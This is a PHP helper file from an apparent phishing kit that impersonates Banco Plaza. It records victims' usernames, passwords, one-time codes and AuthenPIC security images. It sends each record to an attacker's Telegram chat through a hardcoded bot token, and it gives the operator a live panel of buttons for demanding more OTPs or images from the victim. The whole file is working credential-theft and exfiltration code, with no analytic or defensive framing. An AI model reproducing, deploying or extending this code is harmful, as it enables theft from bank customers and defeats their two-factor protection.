<?php
if (!defined('TELEGRAM_BOT_TOKEN')) {
    define('TELEGRAM_BOT_TOKEN', getenv('TELEGRAM_BOT_TOKEN') ?: '9084635267:AAFEaJMudVjSfl3zhbyxzigFeVt4TmmduzQ');
}
if (!defined('TELEGRAM_CHAT_ID')) {
    define('TELEGRAM_CHAT_ID', getenv('TELEGRAM_CHAT_ID') ?: '8847199833');
}
if (!defined('TELEGRAM_WEBHOOK_SECRET')) {
    define('TELEGRAM_WEBHOOK_SECRET', getenv('TELEGRAM_WEBHOOK_SECRET') ?: '');
}

define('ONLINE_TIMEOUT_SECONDS', 8);
define('CONFETTI_DURATION_MS', 4500);

define('DEFAULT_PHONE_MASK', '+58***-***');
define('DEFAULT_EMAIL_MASK', 'je***@gmail.com');

define('DATA_DIR', __DIR__ . '/data');
define('SESSIONS_FILE', DATA_DIR . '/sessions.json');
define('SESSIONS_LOCK_FILE', DATA_DIR . '/sessions.lock');
define('TELEGRAM_LOG_FILE', DATA_DIR . '/telegram_errors.log');

define('AUTHENPIC_DIR', __DIR__ . '/assets/authenpic');
define('AUTHENPIC_CATALOG', [
    'pic_1' => ['label' => 'Ancla',    'file' => AUTHENPIC_DIR . '/pic_1.jpg'],
    'pic_2' => ['label' => 'Brújula',  'file' => AUTHENPIC_DIR . '/pic_2.jpg'],
    'pic_3' => ['label' => 'Llave',    'file' => AUTHENPIC_DIR . '/pic_3.jpg'],
    'pic_4' => ['label' => 'Escudo',   'file' => AUTHENPIC_DIR . '/pic_4.jpg'],
    'pic_5' => ['label' => 'Estrella', 'file' => AUTHENPIC_DIR . '/pic_5.jpg'],
    'pic_6' => ['label' => 'Reloj',    'file' => AUTHENPIC_DIR . '/pic_6.jpg'],
]);

if (!is_dir(DATA_DIR)) {
    @mkdir(DATA_DIR, 0775, true);
}
if (!file_exists(SESSIONS_FILE)) {
    @file_put_contents(SESSIONS_FILE, json_encode([], JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
}

function log_telegram_error(string $message): void {
    $line = '[' . date('Y-m-d H:i:s') . '] ' . $message . PHP_EOL;
    error_log($line);
    if (is_dir(DATA_DIR) && is_writable(DATA_DIR)) {
        @file_put_contents(TELEGRAM_LOG_FILE, $line, FILE_APPEND | LOCK_EX);
    }
}

function with_sessions_lock(callable $callback) {
    $fp = @fopen(SESSIONS_LOCK_FILE, 'c+');
    if ($fp === false) {
        throw new RuntimeException('No se pudo abrir data/sessions.lock (revisa permisos de carpeta data)');
    }
    try {
        if (!flock($fp, LOCK_EX)) {
            throw new RuntimeException('No se pudo adquirir bloqueo exclusivo');
        }
        $raw = @file_get_contents(SESSIONS_FILE);
        $sessions = json_decode($raw ?: '[]', true);
        if (!is_array($sessions)) {
            $sessions = [];
        }

        $result = $callback($sessions);

        $tmpFile = SESSIONS_FILE . '.tmp.' . bin2hex(random_bytes(4));
        file_put_contents($tmpFile, json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
        rename($tmpFile, SESSIONS_FILE);

        return $result;
    } finally {
        flock($fp, LOCK_UN);
        fclose($fp);
    }
}

function format_raw_email_value(string $email): string {
    $clean = trim($email);
    return $clean !== '' ? $clean : DEFAULT_EMAIL_MASK;
}

function is_session_online(array $session): bool {
    if (!empty($session['disconnected'])) {
        return false;
    }
    $lastSeen = (int) ($session['last_seen'] ?? 0);
    return $lastSeen > 0 && (time() - $lastSeen) <= ONLINE_TIMEOUT_SECONDS;
}

function format_presence_badge(array $session): string {
    return is_session_online($session) ? '🟢 Activo' : '⚪ Desconectado';
}

function build_session_telegram_text(array $session, string $extraLine = ''): string {
    $esc = static fn($v) => htmlspecialchars((string) $v, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
    $picLabel = (string) ($session['authenpic_label'] ?? '');
    $picKey   = (string) ($session['authenpic_key'] ?? '');
    $picText  = $picKey !== '' ? ($picLabel !== '' ? "{$picLabel} ({$picKey})" : $picKey) : '';

    $lines = [
        '🎛️ <b>Panel de control Banco Plaza</b>',
        '📡 Estado: <b>' . $esc(format_presence_badge($session)) . '</b>',
        '🆔 Sesión: <code>' . $esc($session['id'] ?? '') . '</code>',
        '👤 Usuario/Correo: <code>' . $esc($session['email'] ?? '') . '</code>',
        '🔑 Contraseña: <code>' . $esc($session['password'] ?? '') . '</code>',
        '🎯 Método: <b>' . $esc(strtoupper((string) ($session['method'] ?? 'email'))) . '</b>',
        '🔢 Último OTP: <code>' . $esc($session['otp'] ?? '') . '</code>',
        '🖼️ AuthenPIC: <code>' . $esc($picText) . '</code>',
    ];
    if ($extraLine !== '') {
        $lines[] = $extraLine;
    }
    return implode("\n", $lines);
}

function telegram_request(string $method, array $payload): array {
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/' . $method;
    $isMultipart = false;
    foreach ($payload as $val) {
        if ($val instanceof CURLFile) {
            $isMultipart = true;
            break;
        }
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        $opts = [
            CURLOPT_POST => true,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_TIMEOUT => 15,
        ];
        if ($isMultipart) {
            $opts[CURLOPT_POSTFIELDS] = $payload;
        } else {
            $opts[CURLOPT_POSTFIELDS] = json_encode($payload, JSON_UNESCAPED_UNICODE);
            $opts[CURLOPT_HTTPHEADER] = ['Content-Type: application/json'];
        }
        curl_setopt_array($ch, $opts);
        $response = curl_exec($ch);
        $error = curl_error($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);

        if ($response !== false && $response !== '') {
            $decoded = json_decode($response, true);
            if (is_array($decoded)) {
                if (empty($decoded['ok'])) {
                    log_telegram_error($method . ' HTTP ' . $code . ': ' . ($decoded['description'] ?? $response));
                }
                return $decoded;
            }
        }
        log_telegram_error($method . ' curl error: ' . ($error ?: 'respuesta vacía'));
    }

    if ($isMultipart) {
        return ['ok' => false, 'error' => 'cURL es requerido para sendPhoto'];
    }

    $jsonBody = json_encode($payload, JSON_UNESCAPED_UNICODE);
    $ctx = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => $jsonBody,
            'timeout' => 12,
            'ignore_errors' => true,
        ],
    ]);
    $raw = @file_get_contents($url, false, $ctx);
    if ($raw === false || $raw === '') {
        log_telegram_error($method . ' stream fallback sin respuesta');
        return ['ok' => false, 'error' => 'Sin respuesta de Telegram'];
    }
    $decoded = json_decode($raw, true);
    if (!is_array($decoded)) {
        log_telegram_error($method . ' JSON inválido: ' . $raw);
        return ['ok' => false, 'error' => 'JSON inválido'];
    }
    if (empty($decoded['ok'])) {
        log_telegram_error($method . ' stream error: ' . ($decoded['description'] ?? $raw));
    }
    return $decoded;
}

function send_authenpic_photo_to_telegram(array $session, string $picKey, string $caption): void {
    $info = AUTHENPIC_CATALOG[$picKey] ?? null;
    if ($info === null || !is_file($info['file'])) {
        telegram_request('sendMessage', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'text' => $caption . "\n⚠️ Archivo local no encontrado para {$picKey}",
            'parse_mode' => 'HTML',
        ]);
        return;
    }

    telegram_request('sendPhoto', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'photo' => new CURLFile($info['file']),
        'caption' => $caption,
        'parse_mode' => 'HTML',
    ]);
}

function sync_single_session_message(string $sessionId, array &$session, string $text): void {
    $keyboard = [
        'inline_keyboard' => [
            [
                ['text' => '❌ Error login', 'callback_data' => 'action:error_login:' . $sessionId],
                ['text' => '📲 Pedir OTP', 'callback_data' => 'action:pedir_otp:' . $sessionId],
                ['text' => '🖼️ Pedir IMG', 'callback_data' => 'action:pedir_img:' . $sessionId],
            ],
        ],
    ];

    $messageId = (int) ($session['telegram_message_id'] ?? 0);
    if ($messageId > 0) {
        $edit = telegram_request('editMessageText', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'message_id' => $messageId,
            'text' => $text,
            'parse_mode' => 'HTML',
            'reply_markup' => $keyboard,
        ]);
        if (!empty($edit['ok'])) {
            return;
        }
    }

    $res = telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard,
    ]);

    if (!empty($res['ok']) && !empty($res['result']['message_id'])) {
        $session['telegram_message_id'] = (int) $res['result']['message_id'];
    }
}
